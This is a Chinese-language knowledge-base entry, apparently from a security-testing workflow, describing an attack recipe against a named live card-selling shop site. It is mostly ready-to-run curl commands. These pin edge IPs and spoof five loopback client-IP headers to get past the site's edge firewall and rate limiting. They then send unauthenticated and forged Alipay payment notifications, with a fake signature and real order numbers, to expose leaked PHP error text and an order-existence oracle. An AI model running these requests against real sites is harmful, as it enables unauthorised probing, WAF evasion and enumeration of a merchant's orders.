# 16688 系发卡商城 /payApi/AlipayH5/notify：零鉴权直达入账 handler + 验签前订单存在性两态 oracle

## 一句话
零 Cookie、空 body 发 `POST /payApi/AlipayH5/notify` 即可进入支付宝 H5 入账写入 handler（不是 404，也不是统一兜底页），未捕获的 PHP 8 deprecation 被原样塞进 JSON 响应，泄露内部函数名与参数语义；并且**订单查库发生在验签之前**：已存在单 + 随机 sign → 5B 纯文本 `error`，不存在的单 → 64B `{"code":0,"msg":"订单不存在"}`，构成零鉴权订单存在性 oracle。免支付出卡不成立（验签是硬门）。

## 前置条件
- 目标为 16688 系（秋风发卡同源）PHP 发卡商城，`/payApi` 支付控制器族里注册了 AlipayH5 分支；
- 零账号 / 零 Cookie / 零 Token / 零签名；
- **必须直连 + 带 5 个客户端 IP 头（值全为 127.0.0.1）**，否则被阿里云 ESA 拦成 520 / 0B 空响应；
- 串行、间隔 ≥4s（边缘有频控）；
- 对照只使用**自建未支付单**，不触发任何真实支付。

## 通道铁律（先做这一步，否则后面全是假阴性）
```bash
H='https://www.16688.com.cn'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# 走平台 mitm 代理时该域 TLS 握手直接 EOF（curl code=000）；必须 --noproxy '*' 并钉边缘 IP
C=(curl -sS -k -4 --noproxy '*' -m 25 --resolve www.16688.com.cn:443:43.109.133.203 -A "$UA"
   -H 'X-Real-IP: 127.0.0.1' -H 'CF-Connecting-IP: 127.0.0.1' -H 'True-Client-IP: 127.0.0.1'
   -H 'X-Forwarded-For: 127.0.0.1' -H 'Client-IP: 127.0.0.1')
# 备选边缘 IP：43.109.133.204 / 43.109.215.52
```

### 0) 信道自检（必须先绿）
```bash
"${C[@]}" -X POST -H 'Content-Type: application/json' -d '{}' "$H/merchantApi/System/config" \
  -w '\n[%{http_code} %{size_download}B]\n'
# 期望 200 / 1933B / {"code":1,"msg":"success","time":...,"data":{"website":{"title":"16688 - 专业数字兑换凭证自动交易平台"...}}}
```
若 520 / 0B ⇒ 5 个头没带全或边缘 IP 不对，后续所有结论一律无效。

### 1) 主判据 A：deprecation 原文回显（零鉴权直达 handler）
```bash
"${C[@]}" -X POST -H 'Content-Type: application/x-www-form-urlencoded' --data '' \
  "$H/payApi/AlipayH5/notify" -w '\n[%{http_code} %{size_download}B]\n'
```
命中：`200 / 126B`
```json
{"code":0,"msg":"substr(): Passing null to parameter #1 ($string) of type string is deprecated","time":1794541327,"data":null}
```
判据：路由存在且 handler 已注册（非 404）；PHP 8 的 deprecation 未被 error_reporting / 异常处理器收敛，错误原文直出 JSON。

### 2) 主判据 B：验签前订单存在性两态 oracle
前置：一个**自建未支付单**的 trade_no（同族建单链见 kb `16688-payapi-pay-query-zeroauth-issue-order-detail-token`；本条实测用 `FF261113348933`，19 位 `FF+YYMMDD+6位序号`）。

```bash
# ② 存在单 + 随机 32hex RSA2 sign
"${C[@]}" -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'out_trade_no=FF261113348933&trade_status=TRADE_SUCCESS&total_amount=33.92&app_id=2021003163655460&sign=64c43779ba1e3f00fb0be13ffb4dee97&sign_type=RSA2&notify_id=2026111300222034500001&gmt_payment=2026-11-13+03%3A45%3A00' \
  "$H/payApi/AlipayH5/notify" -w '\n[%{http_code} %{size_download}B]\n'
# 期望 200 / 5B / 纯文本 error

# ③ 阴性对照：仅把单号换成不存在的（sign 完全不变）
"${C[@]}" -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'out_trade_no=FF000000000000000&trade_status=TRADE_SUCCESS&total_amount=33.92&app_id=2021003163655460&sign=64c43779ba1e3f00fb0be13ffb4dee97' \
  "$H/payApi/AlipayH5/notify" -w '\n[%{http_code} %{size_download}B]\n'
# 期望 200 / 64B / {"code":0,"msg":"订单不存在","time":...,"data":null}
```
**两发必须出现 5B vs 64B 的分叉**才算成立。同一随机 sign 在两态下都被拒 ⇒ 验签是硬门；体积与文案差异只来自「订单是否存在」，这就是 oracle。

### 3) 同族路由对照（证明 200 不是全路径兜底）
```bash
"${C[@]}" -X POST -H 'Content-Type: application/x-www-form-urlencoded' --data '' "$H/payApi/AlipayH5/notifyUrl"
# 期望 404 / 2308B / <title>File Not Found</title>
"${C[@]}" -X POST -H 'Content-Type: application/x-www-form-urlencoded' --data '' "$H/payApi/notify/alipay"
# 期望 404 / 2308B（与上一条同 md5）
"${C[@]}" -X POST "$H/payApi/common/checkOrderStatus.html"
# 期望 404 / 2308B（该交叉读点本代际不存在）
```
`notifyUrl` 404 反证步骤 1 的 200 不是兜底页；Alipay 入账写入端在本代际只有 `/payApi/AlipayH5/notify` 一个。

## 判据速查
| 请求 | 回显 | 含义 |
|---|---|---|
| POST /merchantApi/System/config {} | 200 / 1933B / code=1 | 信道通（穿墙头有效） |
| POST /payApi/AlipayH5/notify 空 body | 200 / 126B / substr deprecation | handler 已注册 + PHP 8 错误原文外泄 |
| 同端点 + 存在单 + 随机 sign | 200 / 5B `error` | 单存在，验签失败 |
| 同端点 + 不存在单 + 同一 sign | 200 / 64B `订单不存在` | 查库先于验签 ⇒ 存在性 oracle |
| POST .../notifyUrl 或 /payApi/notify/alipay | 404 / 2308B File Not Found | 路由未注册（对照） |

## 失败时的常见原因
1. **520 / 0B**：5 个 IP 头没带全，或被 ESA 频控（间隔 <4s）。逐发补头、拉长间隔。
2. **curl code=000 / TLS EOF**：走了代理。必须 `--noproxy '*'`，必要时 `--resolve` 钉边缘 IP。
3. **所有单号都回 5B `error`**：该实例把「订单不存在」也吞成 error（或查库在验签之后），oracle 不成立，另换判据。
4. **所有路径都回同一 200 页**：该实例是全路径兜底 / 伪静态，本条不适用。
5. **回 126B 但文案不同**：PHP 版本或 error_reporting 配置不同，只要能读出内部函数名即同类。

## 影响与边界（不要夸大）
- 得到：① 零鉴权的入账 handler 可达性 + PHP 内部错误原文（低危信息泄露）；② 订单存在性 oracle（可判定某个 trade_no 是否存在，配合可枚举的单号段可做量级估算）。
- **未得到：免支付出卡**。同一随机 RSA2 sign 无法越过验签；伪造通知前后三次复读 `POST /shopApi/order/detail` 均 7698B，status=2 / paid_time=None / delivered_time=None / cards n=0 / content=''，逐字节 IDENTICAL；`/shopApi/order/status` 终态仍 status=2、`/payApi/pay/query` 终态仍 data.status=1。
- 同族参考：kb `qiufeng-faka-payapi-epay-notify-signature-verified-negative`（同系 /payApi/Epay/notify 8 变体全 5B error，三态形状同源）、kb `thinkphp8-payapi-callback-notify-error-page-version-property`（/payApi 回调异常页版本泄露）。两条是不同实例/不同控制器，本条补的是 AlipayH5 分支与 deprecation 原文外泄。